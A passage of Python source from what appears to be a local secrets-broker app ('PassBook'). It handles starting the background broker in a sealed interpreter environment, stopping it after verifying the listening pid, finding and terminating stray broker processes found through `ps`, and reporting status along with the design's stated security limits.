    payload = {"op": "vault", "workspace": workspace or _here(root)}
    if workspace:
        payload["workspace"] = workspace
    answer = _ask(payload, root=root, report_transport_error=True)
    if answer is None:
        return {"ok": False, "running": False, "unlocked": False,
                "error": "no broker is running"}
    return answer if answer.get("status") == "unavailable" else {**answer, "running": True}


# ── lifecycle ──────────────────────────────────────────────────────────────


def _version_numbers(text: str) -> tuple[int, ...]:
    try:
        return tuple(int(part) for part in str(text).split("."))
    except ValueError:
        return ()


def _service_program(package: Path) -> tuple[Path, dict[str, str], Path]:
    """Which interpreter runs the service, in what environment, and the folder of modules it runs.

    * The app's own copy starts it on the app's interpreter, sealed the way the app seals its own (no variable that
      adds code to an interpreter or switches PassBook's checks off), so that the window can tell it is the app's
      (passbook_service.py) and nothing outside the app has code in it.
    * The command installed in a terminal starts the installed app's service instead of its own, when the app
      carries one at least as new, and nothing in this environment asks for PassBook to run differently
      (`PASSBOOK_*`, `HIVE_ENV_*`, which the app's service would drop). Then the service holding the vault's key
      runs code no program of yours can edit, and the window can sign in to it.
    * Otherwise, as before: this interpreter, with this copy's modules first.
    """
    plain = (Path(sys.executable), {**os.environ, "PYTHONPATH": os.pathsep.join(
        [str(package), os.environ.get("PYTHONPATH", "")]).rstrip(os.pathsep)}, package)
    if _WINDOWS:
        return plain
    try:
        import passbook_service
    except ImportError:
        return plain
    runtime = passbook_service.own_runtime()
    if runtime is not None:
        return runtime["python"], passbook_service.sealed_environment(os.environ, runtime["cli"]), runtime["cli"]
    installed = "site-packages" in Path(__file__).resolve().parts
    switched = any(name.upper().startswith(("PASSBOOK_", "HIVE_ENV_")) for name in os.environ)
    app = passbook_service.installed_app() if installed and not switched else None
    if app and _version_numbers(app["version"]) >= _version_numbers(_package_version()) > ():
        return app["python"], passbook_service.sealed_environment(os.environ, app["cli"]), app["cli"]
    return plain


def start(*, root: Path | None = None, wait: float = 5.0) -> dict[str, Any]:
    """Start the broker in the background."""
    live = _ask({"op": "ping"}, root=root, timeout=1.0)
    if live and live.get("ok"):
        return {"ok": True, "already": True, "pid": live.get("pid"), "path": endpoint(root)}
    package = Path(__file__).resolve().parent
    # Outliving the command that started it is the entire point: the broker
    # holds the data key for the session that follows. `start_new_session` is
    # the POSIX spelling and Windows ignores it silently, so there the broker
    # stayed in its parent's console and died with it — a sign-in that lasted
    # exactly as long as the process that asked for it.
    if _WINDOWS:
        detach = {"creationflags": _DETACHED_PROCESS | _CREATE_NEW_PROCESS_GROUP}
    else:
        detach = {"start_new_session": True}
    # The store goes on the command line, always last so a path containing
    # spaces survives the round trip through `ps`. Two reasons, both earned:
    # `start(root=X)` used to watch X while the child bound whatever the
    # environment said, which simply timed out; and a broker that names its own
    # store is a broker `strays()` can place later without process forensics.
    store = store_root(root).absolute()
    python, environment, modules = _service_program(package)
    # The updater replaces the entire bundle, including cli/. PYTHONPATH
    # locates the modules. Keep the process in a stable, project-free folder
    # even while an active call delays migration to the new interpreter.
    environment["HIVE_HOME"] = str(store)
    process = subprocess.Popen(
        [str(python), "-m", "passbook_broker", SERVE_FLAG, f"{ROOT_FLAG}={store}"],
        cwd=modules.anchor, **detach,
        stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE,
        env=environment,
    )
    deadline = time.monotonic() + wait
    while time.monotonic() < deadline:
        live = _ask({"op": "ping"}, root=root, timeout=1.0)
        if live and live.get("ok"):
            return {"ok": True, "already": live.get("pid") != process.pid,
                    "pid": live.get("pid"), "path": endpoint(root)}
        if process.poll() is not None:
            detail = (process.stderr.read().decode("utf-8", "replace").strip() if process.stderr else "")
            return {"ok": False, "detail": detail.splitlines()[-1] if detail else "the broker exited at once"}
        time.sleep(0.05)
    return {"ok": False, "detail": f"the broker did not start within {wait:g}s"}


def _forget_socket(root: Path | None) -> None:
    """Remove the socket file, where there is one.

    A named pipe is not a file: it exists only while a process holds it, so
    there is nothing left behind to tidy up on Windows.
    """
    if not _WINDOWS:
        socket_path(root).unlink(missing_ok=True)


def _already_gone(root: Path | None) -> dict[str, Any]:
    """Tidy up after a broker that is not there any more."""
    _forget_socket(root)
    pid_path(root).unlink(missing_ok=True)
    return {"ok": True, "detail": "The broker was already gone; cleaned up after it."}


def _listener_pid(root: Path | None) -> int | None:
    """Ask the kernel. A stale pid file may now name an unrelated process."""
    import passbook_lineage

    try:
        with _dial(root, 1.0) as client:
            pid = passbook_lineage.peer_pid(client)
    except (FileNotFoundError, ConnectionRefusedError):
        return None
    if not pid or pid <= 1 or pid == os.getpid():
        raise OSError("could not identify the background service")
    return pid


def stop(*, root: Path | None = None, expected_pid: int | None = None) -> dict[str, Any]:
    try:
        pid = _listener_pid(root)
        if expected_pid and pid != expected_pid:
            return {"ok": False, "detail": "The service already changed during the update."}
        if pid is None:
            return _already_gone(root)
        try:
            recorded = int(pid_path(root).read_text(encoding="utf-8").strip())
        except (OSError, ValueError):
            recorded = None
        if recorded != pid:
            # Recover even with missing metadata, but never signal a process
            # based on a pid supplied in a message alone.
            live = _ask({"op": "ping"}, root=root, timeout=1.0) or {}
            if not live.get("ok") or live.get("pid") != pid:
                return {"ok": False, "detail": "Could not verify the service listening here."}
        os.kill(pid, 15)
        if not _WINDOWS:
            # A suspended service cannot run its SIGTERM cleanup until resumed.
            import signal

            with contextlib.suppress(ProcessLookupError):
                os.kill(pid, signal.SIGCONT)
    except ProcessLookupError:
        return _already_gone(root)
    except OSError as error:
        if getattr(error, "winerror", None) == _ERROR_INVALID_PARAMETER:
            return _already_gone(root)
        return {"ok": False, "detail": f"Could not stop the broker: {error}"}

    # During shutdown the service stops answering pings *before* it has
    # finished closing its children. Do not unlink a live or replacement
    # socket. The service closes its own socket after the children exit.
    deadline = time.monotonic() + 15
    while time.monotonic() < deadline:
        if not _WINDOWS and not socket_path(root).exists():
            break
        try:
            if _listener_pid(root) != pid:
                break
        except OSError:
            pass  # a full listen backlog is not evidence the service exited
        time.sleep(0.1)
    else:
        return {"ok": False, "detail": "The background service is still stopping. Try again shortly."}
    try:
        if pid_path(root).read_text(encoding="utf-8").strip() == str(pid):
            pid_path(root).unlink(missing_ok=True)
    except OSError:
        pass
    return {"ok": True, "detail": "Stopped.", "pid": pid}


# ── strays ─────────────────────────────────────────────────────────────────
#
# A broker whose store was deleted now stands down on its own (see `serve`), so
# nothing new can end up here. What is left is the older population: brokers
# started before that landed, which are still listening on sockets in
# directories that stopped existing hours ago and still holding whatever data
# key was last signed in. They cannot be found through the store — the store is
# what went missing — so they are found through the process table.


def _broker_processes() -> list[tuple[int, str]]:
    """`(pid, command)` for every broker process on this machine.

    `ps` rather than a process library: nothing to add to the dependencies, no
    `/proc` to assume, and the broker only runs where AF_UNIX does anyway. A
    machine where this cannot be answered reports nothing rather than guessing.
    """
    # `-ww` is the whole reason this works. Without it `ps` truncates each line
    # to the terminal width, and on a CI runner that cut the broker off at
    # `... -m passbook_broker --`, mid-flag: the match failed, and had it
    # matched, `--root=` would have been missing too, so a stray could never
    # have been placed. Not a formatting preference — a correctness one.
    #
    # Two spellings after that, because `pid=,command=` is one option string to
    # procps and two to BSD `ps`. The second is the portable form, with a header
    # line to skip.
    for argv, skip_header in ((["ps", "-eww", "-o", "pid=,command="], False),
                              (["ps", "-eww", "-o", "pid,args"], True),
                              (["ps", "-eo", "pid,args"], True)):
        try:
            listing = subprocess.run(argv, capture_output=True, text=True, timeout=5)
        except (OSError, subprocess.SubprocessError):
            continue
        if listing.returncode != 0:
            continue
        lines = listing.stdout.splitlines()
        found = _brokers_in(lines[1:] if skip_header else lines)
        if found:
            return found
    return []


def _brokers_in(lines: Iterable[str]) -> list[tuple[int, str]]:
    """Pick the broker processes out of `ps` output.

    Matched on the consecutive run `-m passbook_broker --serve` appearing
    anywhere in the arguments, rather than at a fixed position. Position was the
    first version and it was too strict: it assumed the interpreter is always
    argv[0] with nothing before the module flag, which held on the machine it
    was written on and not on the CI runners, where the test that proves strays
    are reported found none at all.

    Still not "mentions the broker somewhere" — a shell one-liner or an editor
    with this file open says `passbook_broker` too, and the difference matters
    because `clear_strays` signals what this returns. The three words have to
    run together, which nothing but the spawn produces.
    """
    wanted = ["-m", "passbook_broker", SERVE_FLAG]
    found = []
    for line in lines:
        number, _, command = line.strip().partition(" ")
        words = command.split()
        if not any(words[i:i + 3] == wanted for i in range(max(0, len(words) - 2))):
            continue
        try:
            found.append((int(number), command.strip()))
        except ValueError:
            continue
    return found


def strays(*, root: Path | None = None) -> list[dict[str, Any]]:
    """Brokers running here that nothing can reach.

    A `root` of "" means a broker this version cannot place: it was started by a
    PassBook that did not write its store on its command line, so whether it is
    stray is genuinely unknown and it is reported as unknown rather than swept
    up. `clear_strays` will not touch those.
    """
    mine = os.getpid()
    # The one broker we can identify without it telling us: the pid this store
    # wrote down, while this store's socket is still there to be dialled.
    here = 0
    if socket_path(root).exists():
        try:
            here = int(pid_path(root).read_text(encoding="utf-8").strip())
        except (OSError, ValueError):
            here = 0
    out: list[dict[str, Any]] = []
    for pid, command in _broker_processes():
        if pid == mine:
            continue
        # Always the last argument, so a store path with spaces in it survives.
        store = command.partition(f" {ROOT_FLAG}=")[2].strip()
        if store:
            socket_file = Path(store) / SOCKET_FILENAME
            try:
                if socket_file.exists():
                    continue  # reachable, and therefore somebody's working broker
            except OSError:
                continue  # not a path this machine can even answer for
            out.append({"pid": pid, "root": store,
                        "detail": f"nothing left at {socket_file}"})
        elif pid != here:
            out.append({"pid": pid, "root": "", "detail":
                        "started by an older PassBook, which did not record its store"})
    return out


def clear_strays(*, root: Path | None = None) -> dict[str, Any]:
    """Stop the strays we can place. Never the ones we cannot.

    SIGTERM, not SIGKILL: a broker handles it and leaves through its own
    shutdown, which is what zeroes the data key on the way out.
    """
    stopped: list[dict[str, Any]] = []
    failed: list[dict[str, Any]] = []
    unknown: list[dict[str, Any]] = []
    for item in strays(root=root):
        if not item["root"]:
            unknown.append(item)
            continue
        try:
            os.kill(item["pid"], 15)
        except ProcessLookupError:
            stopped.append(item)  # gone between listing it and asking it to go
        except OSError as error:
            failed.append({**item, "detail": str(error)})
        else:
            stopped.append(item)
    return {"ok": not failed, "stopped": stopped, "failed": failed, "unknown": unknown}


def status(*, root: Path | None = None) -> dict[str, Any]:
    """Whether it is up, and what it would decide. Never a value."""
    policy = read_policy(root)
    live = _ask({"op": "status"}, root=root)
    return {
        "running": bool(live and live.get("ok")),
        "path": endpoint(root),
        "policy_path": str(policy_path(root)),
        "mode": policy["default"].get("mode", access.DEFAULT_MODE),
        "apps": sorted(policy["apps"]),
        "sessions": access.sessions(root=root),
        "pending": (live or {}).get("pending", []),
        "sending": (live or {}).get("sending", []),
        "allowances": (live or {}).get("allowances", []),
        "activeCalls": (live or {}).get("activeCalls", 0),
        "sync": (live or {}).get("sync", {}),
        "keys": (live or {}).get("keys", []),
        # Stated here so it reaches anything that renders this, not only someone
        # who read the docstring.
        "limits": (
            "Any process running as you can connect and claim to be any app, the "
            "store file is still readable directly, and stopping the broker "
            "restores full access. This makes reads recorded and narrow, not "
            "unauthorised reads impossible."
        ),
    }


def _drop_stderr() -> None:
    """Point this process's error output at nothing.

    `start` hands a started service a pipe for its error output, to report a failure to start, and stops reading it
    the moment the service answers. Every later write to it raised BrokenPipeError in whatever was writing: on
    2026-12-14 that was a paired agent's request, answered with a bare "could not complete this request"."""
    try:
        sys.stderr.flush()
    except (OSError, ValueError):
        pass
    try:
        quiet = os.open(os.devnull, os.O_WRONLY)
    except OSError:
        return
    try:
        os.dup2(quiet, 2)
    except OSError:
        pass
    finally:
        os.close(quiet)


if __name__ == "__main__":
    if SERVE_FLAG in sys.argv:
        named = next((arg[len(ROOT_FLAG) + 1:] for arg in sys.argv
                      if arg.startswith(f"{ROOT_FLAG}=")), "")
        started = threading.Event()
        # Once it answers, nobody reads the pipe `start` gave it: leave it before anything writes there.
        threading.Thread(target=lambda: started.wait() and _drop_stderr(), daemon=True,
                         name="passbook-quiet").start()
        serve(root=Path(named) if named else None, ready=started)
